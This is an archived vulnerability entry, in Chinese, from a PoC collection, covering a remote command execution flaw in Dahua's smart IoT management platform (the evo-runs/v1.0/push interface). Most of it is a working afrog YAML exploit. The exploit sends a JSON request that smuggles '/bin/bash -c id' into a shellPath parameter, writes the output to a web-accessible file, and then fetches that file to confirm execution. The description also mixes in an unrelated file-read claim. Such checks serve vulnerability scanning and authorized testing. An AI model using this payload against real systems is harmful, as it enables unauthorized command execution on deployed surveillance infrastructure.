---
title: 'dahua-zhinengwulian-evo-runsv1-0push-rce: 大华智能物联管理平台evo-runs/v1.0/push接口存在远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智能物联管理平台evo runs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhinengwulian-evo-runsv1-0push-rce.yaml
biupoc_url: https://poc.biu.life/ti/0W4sdL0JRirCLe4EEY_vS2nd63h_YujQmkZxC9oQQ7yS7gSxVPpcv7Buxze0bdbGpdMSLEJ1RVvJt6uO1cXfldCqFzPHhsSrGF0IhWXRAmNwLovMstq82UOkv5bOBrfPPL-exdyMKIQsEB1CSeTWpO6SfJVT-1wxUf7nEavV56a_GBCq7HYwoU-C3nzyTkiPTuxWEw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://www.cnblogs.com/Domren/articles/19010351
- https://cn-sec.com/archives/4617551.html
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://cn-sec.com/archives/4662694.html
- https://cn-sec.com/archives/4357593.html
- https://ddpoc.com/DVB-2025-9643.html
- https://blog.csdn.net/yxr520yj/article/details/144996039
---

# dahua-zhinengwulian-evo-runsv1-0push-rce: 大华智能物联管理平台evo-runs/v1.0/push接口存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0W4sdL0JRirCLe4EEY_vS2nd63h_YujQmkZxC9oQQ7yS7gSxVPpcv7Buxze0bdbGpdMSLEJ1RVvJt6uO1cXfldCqFzPHhsSrGF0IhWXRAmNwLovMstq82UOkv5bOBrfPPL-exdyMKIQsEB1CSeTWpO6SfJVT-1wxUf7nEavV56a_GBCq7HYwoU-C3nzyTkiPTuxWEw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智能物联管理平台evo runs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华ICC智能物联综合管理平台对技术组件进行模块化和松耦合，将解决方案分层分级，提高面向智慧物联的数据接入与生态合作能力。该系统存在任意文件读取漏洞，会造成敏感信息泄露。大华智能物联管理平台evo-runs/v1.0/push和evo-runs/v1.0/receive接口存在远程命令执行漏洞

## PoC

```yaml
id: dahua-zhinengwulian-evo-runsv1-0push-rce

info:
  name: 大华智能物联管理平台evo-runs/v1.0/push接口存在远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    大华ICC智能物联综合管理平台对技术组件进行模块化和松耦合，将解决方案分层分级，提高面向智慧物联的数据接入与生态合作能力。该系统存在任意文件读取漏洞，会造成敏感信息泄露。大华智能物联管理平台evo-runs/v1.0/push和evo-runs/v1.0/receive接口存在远程命令执行漏洞
  reference:
    - https://cn-sec.com/archives/4357593.html
  tags: dahua,rce
  created: 2025/08/18

set:
  hostname: request.url.host
  randstr: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /evo-runs/v1.0/push
      headers:
        Content-Type: application/json
        X-Subject-Headerflag: ADAPT
      body: |
        {   "method": "agent.ossm.mapping.config",   "info": {     "configure": "abcd",     "filePath": "haha",     "paramMap": {       "shellPath": "/bin/bash -c id>/opt/evoWpms/static/{{randstr}}.txt",       "filePath": "abc"     },     "requestIp": ""   }  }
    expression: >-
      response.status == 200 && response.raw.bcontains(b"success") && response.raw.bcontains(b"true")

  r1:
    request:
      method: GET
      path: /static/{{randstr}}.txt
    expression: >-
      response.status == 200 && 
      "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.raw)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dahua-zhinengwulian-evo-runsv1-0push-rce-大华智能物联管理平台evo-runs-v1-0-push接口存在远程命令执行漏洞.yaml`](../../pocs/2025/2025_dahua-zhinengwulian-evo-runsv1-0push-rce-大华智能物联管理平台evo-runs-v1-0-push接口存在远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-zhinengwulian-evo-runsv1-0push-rce.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://www.cnblogs.com/Domren/articles/19010351
- https://cn-sec.com/archives/4617551.html
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://cn-sec.com/archives/4662694.html
- https://cn-sec.com/archives/4357593.html
- https://ddpoc.com/DVB-2025-9643.html
- https://blog.csdn.net/yxr520yj/article/details/144996039
